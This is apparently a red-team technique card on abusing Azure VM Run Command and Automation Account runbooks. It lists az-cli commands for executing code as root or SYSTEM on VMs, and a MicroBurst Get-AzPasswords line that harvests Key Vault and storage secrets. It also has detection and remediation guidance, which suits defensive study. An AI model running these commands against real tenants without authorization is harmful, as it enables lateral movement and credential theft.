---
id: CLOUD-AZURE-RUNCOMMAND-AUTOMATION
title: "Azure VM Run Command & Automation Account Abuse"
category: cloud
attack: ["T1651", "T1059.001", "T1059.004", "T1078.004"]
platforms: ["cloud", "windows", "linux"]
tags: ["azure", "runcommand", "automation", "lateral-movement", "managed-identity"]
tools: ["az-cli", "microburst", "powerzure"]
risk: high
---
# Azure VM Run Command & Automation Account Abuse

> **ATT&CK:** T1651, T1059.001, T1059.004, T1078.004 · **Category:** Cloud · **Platforms:** cloud, windows, linux · **OPSEC risk:** high

## Overview

An Entra ID principal with the right Azure RBAC (e.g. Virtual Machine Contributor or a role granting Microsoft.Compute/virtualMachines/runCommand/action) can execute commands as SYSTEM/root on any VM through the Run Command extension, with no RDP/SSH, network access, or local credentials. Separately, Contributor over an Automation Account lets you create or edit a runbook that executes as the account's RunAs or managed identity, giving code execution with that identity's permissions. Both are standard Azure lateral-movement and privilege-escalation paths.

## Commands

```bash
# Enumerate VMs and their OS so you pick the right Run Command document.
az vm list -d --query '[].{name:name,rg:resourceGroup,os:storageProfile.osDisk.osType}' -o table
# Execute as root on a Linux VM via the guest extension.
az vm run-command invoke --name <VM_NAME> --resource-group <RG> --command-id RunShellScript --scripts "id; hostname"
# Execute as SYSTEM on a Windows VM.
az vm run-command invoke --name <VM_NAME> --resource-group <RG> --command-id RunPowerShellScript --scripts "whoami; hostname"
# Enumerate Automation runbooks you can edit/publish to run as the Automation identity.
az automation runbook list --automation-account-name <AA_NAME> --resource-group <RG> -o table
# Harvest Key Vault, App Service, Automation RunAs and Storage secrets from the authenticated context (NetSPI MicroBurst).
Import-Module ./MicroBurst.psm1; Get-AzPasswords -Verbose
# PowerZure wrapper for Run Command tradecraft and Automation abuse.
Import-Module ./PowerZure.ps1; Invoke-AzureRunCommand -VM <VM_NAME> -Command "whoami"
```

## Detection & OPSEC

Run Command and Automation actions are recorded in the Azure Activity Log as Microsoft.Compute/virtualMachines/runCommand/action and Microsoft.Automation/* operations, with the caller UPN/object ID, target resource and source IP. On the VM, Run Command executes via the guest agent and leaves traces in extension logs (/var/log/azure or C:\WindowsAzure\Logs), and onboarded Defender for Endpoint sees the spawned process tree under the agent. Microsoft Defender for Cloud alerts on suspicious Run Command use and anomalous runbook activity; Get-AzPasswords is noisy because it rapidly enumerates many resource types. High risk: Run Command as SYSTEM with a cloud-side audit record is a strong, timestamped detection.

## Remediation

Apply least-privilege RBAC: avoid granting Contributor/VM Contributor broadly and use custom roles that exclude runCommand/action where operators do not need it; prefer PIM just-in-time elevation and Conditional Access on management actions. Lock down Automation Accounts: use managed identities over legacy RunAs, restrict who can edit/publish runbooks, and scope hybrid workers. Stream Activity Log and VM guest logs to Sentinel, enable Defender for Cloud and Defender for Servers, and alert on runCommand/action, new or modified runbooks, and first-seen principals performing compute management. Require JIT VM access and disable unused guest extensions.

## References

- https://attack.mitre.org/techniques/T1651/
- https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-services/az-vms.html
- https://github.com/NetSPI/MicroBurst

